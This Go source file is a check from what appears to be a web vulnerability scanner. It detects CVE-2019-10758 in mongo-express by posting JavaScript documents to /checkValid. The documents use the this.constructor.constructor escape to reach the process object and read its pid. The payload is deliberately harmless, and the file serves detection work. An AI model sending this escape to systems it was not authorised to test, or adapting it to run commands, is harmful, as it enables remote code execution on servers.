package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(MongoExpress{}) }

const ruleMongoExpress = "app.mongo-express.cve-2019-10758"

// MongoExpress checks mongo-express for CVE-2019-10758 (before 0.54.0):
// /checkValid evaluates the document it is sent as JavaScript, where
// this.constructor.constructor is Function, outside any sandbox: anyone
// who reaches the console (often with no credentials, or its documented
// admin / pass) runs code on the server. 0.54.0 parses documents with
// mongodb-query-parser, which refuses it.
//
// It isn't left to inject.code: checkValid answers only Valid or Invalid,
// and 0.54.0 evaluates JavaScript-like documents too (safely), so only the
// escape tells them apart. On mongo-express (its page title), it sends two
// documents that reach process through Function: one yields a document
// when process.pid > 0, the other when < 0, each otherwise naming a
// variable that doesn't exist (an exception: Invalid). Valid, then
// Invalid, is the finding. It reads process.pid; nothing runs. Validated
// on 0.53.0 and 0.54.0 in test/labs/mongo-express.
type MongoExpress struct{}

func (MongoExpress) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.mongo-express",
		Name: "mongo-express checkValid code execution (CVE-2019-10758)",
		Description: "On mongo-express, sends /checkValid documents that reach process through Function, valid only " +
			"when a condition on its pid holds: Valid, then Invalid, means anyone reaching it runs code on the server.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "mongo-express", "node", "rce"},
		Rules:         []string{ruleMongoExpress},
	}
}

func (MongoExpress) Run(ctx context.Context, env *engine.Env) error {
	found := false
	for _, ex := range pages(env) {
		if bytes.Contains(ex.Body, []byte("- Mongo Express</title>")) || bytes.Contains(ex.Body, []byte("mongo-express-logo")) {
			found = true
			break
		}
	}
	if !found {
		return nil
	}
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/checkValid"}).String()
	check := func(doc string) (string, *finding.Evidence) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint,
			strings.NewReader(url.Values{"document": {doc}}.Encode()))
		if err != nil {
			return "", nil
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		ex, err := env.HTTP.Do(req)
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			return "", nil
		}
		ev := ex.Evidence()
		ev.Payload = doc
		return strings.TrimSpace(string(ex.Body)), &ev
	}
	missing := "yw_" + strings.ToLower(inject.Letters(8))
	doc := func(cond string) string {
		return `(this.constructor.constructor("return process")().pid` + cond + `?{"yawast":1}:` + missing + `)`
	}
	t, tev := check(doc(">0"))
	if t != "Valid" {
		return nil
	}
	f, fev := check(doc("<0"))
	if f != "Invalid" {
		return nil
	}
	tev.Highlight = "Valid"
	tev.Data = map[string]string{"false_condition": fev.Payload,
		"shown": "the document reached process through Function: Valid when process.pid > 0, Invalid (an exception) when < 0"}
	env.Emit(finding.Finding{RuleID: ruleMongoExpress, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "document", ParameterIn: "body"},
		Evidence: *tev})
	return nil
}
